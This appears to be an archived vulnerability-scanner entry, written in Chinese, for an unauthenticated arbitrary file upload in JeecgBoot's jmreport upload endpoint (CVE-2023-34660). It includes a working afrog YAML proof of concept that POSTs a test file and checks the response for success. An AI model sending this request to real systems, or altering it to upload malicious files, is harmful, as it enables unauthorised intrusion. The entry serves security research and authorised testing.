---
title: 'jeecg-boot-jmreport-upload: jeecg-boot-jmreport接口任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: jeecg
product: jeecg-boot-jmreport-upload
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/Jeecg-boot-jmreport-upload.yaml
biupoc_url: https://poc.biu.life/ti/IdbGoBDVM3MagFE-Nkp8Hr4_6UK5aZw3HHSMVW3dVLuQXlrqVxLmKHmFKvqw8KzP39NmvDksQUvqMUgevlt3grAdgmAF7gPwbeJyjlpgcNx0-VEa9Gu9vQ
references:
- https://github.com/jeecgboot/JeecgBoot/issues/4990
- https://zhuanlan.zhihu.com/p/1888282077968958078
- https://avd.aliyun.com/detail?id=AVD-2023-34660
- https://github.com/jeecgboot/jimureport/issues/4454
- https://www.cnblogs.com/tlnshuju/p/19314624
- https://www.miggo.io/vulnerability-database/cve/CVE-2023-34660
- https://www.cvedetails.com/cve/CVE-2023-34660/
- https://nvd.nist.gov/vuln/detail/CVE-2023-34660
- https://github.com/advisories/GHSA-jf2f-hvxx-4rqx
- https://github.com/jeecgboot/jimureport/issues/2972
---

# jeecg-boot-jmreport-upload: jeecg-boot-jmreport接口任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/IdbGoBDVM3MagFE-Nkp8Hr4_6UK5aZw3HHSMVW3dVLuQXlrqVxLmKHmFKvqw8KzP39NmvDksQUvqMUgevlt3grAdgmAF7gPwbeJyjlpgcNx0-VEa9Gu9vQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：jeecg-boot-jmreport-upload
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

/jeecg-boot/jmreport/upload接口存在未授权任意文件上传，经实测发现上传接口未授权，但访问上传后的文件需要登录，即带token。

## PoC

```yaml
id: jeecg-boot-jmreport-upload

info:
  name: jeecg-boot-jmreport接口任意文件上传漏洞
  author: free2e
  severity: high
  verified: true
  description: |-
    /jeecg-boot/jmreport/upload接口存在未授权任意文件上传，经实测发现上传接口未授权，但访问上传后的文件需要登录，即带token。
  affected: jeecg-boot-jmreport接口
  solutions: 无
  tags: jeecgboot,jmreport,fileupload
  created: 2025/08/22

rules:
  r0:
    request:
      method: POST
      path: /jmreport/upload
      headers:
        Content-Type: multipart/form-data; boundary=------WebKitFormBoundary{{rboundary}}
      body: "\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"file\"; filename=\"aaa.txt\"\r\n\
        Content-Type: text/html\r\n\
        \r\n\
        test123456\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"fileName\"\r\n\
        \r\n\
        aaa.txt\r\n\
        ------WebKitFormBoundary{{rboundary}}\r\n\
        Content-Disposition: form-data; name=\"biz\"\r\n\
        \r\n\
        excel_online\r\n\
        ------WebKitFormBoundary{{rboundary}}--\r\n\
        "
    expression: response.status == 200  && response.body.bcontains(b'"jimureport"')
expression: r0()
```

独立文件：[`pocs/2025/2025_jeecg-boot-jmreport-upload-jeecg-boot-jmreport接口任意文件上传漏洞.yaml`](../../pocs/2025/2025_jeecg-boot-jmreport-upload-jeecg-boot-jmreport接口任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/Jeecg-boot-jmreport-upload.yaml
- https://github.com/jeecgboot/JeecgBoot/issues/4990
- https://zhuanlan.zhihu.com/p/1888282077968958078
- https://avd.aliyun.com/detail?id=AVD-2023-34660
- https://github.com/jeecgboot/jimureport/issues/4454
- https://www.cnblogs.com/tlnshuju/p/19314624
- https://www.miggo.io/vulnerability-database/cve/CVE-2023-34660
- https://www.cvedetails.com/cve/CVE-2023-34660/
- https://nvd.nist.gov/vuln/detail/CVE-2023-34660
- https://github.com/advisories/GHSA-jf2f-hvxx-4rqx
- https://github.com/jeecgboot/jimureport/issues/2972
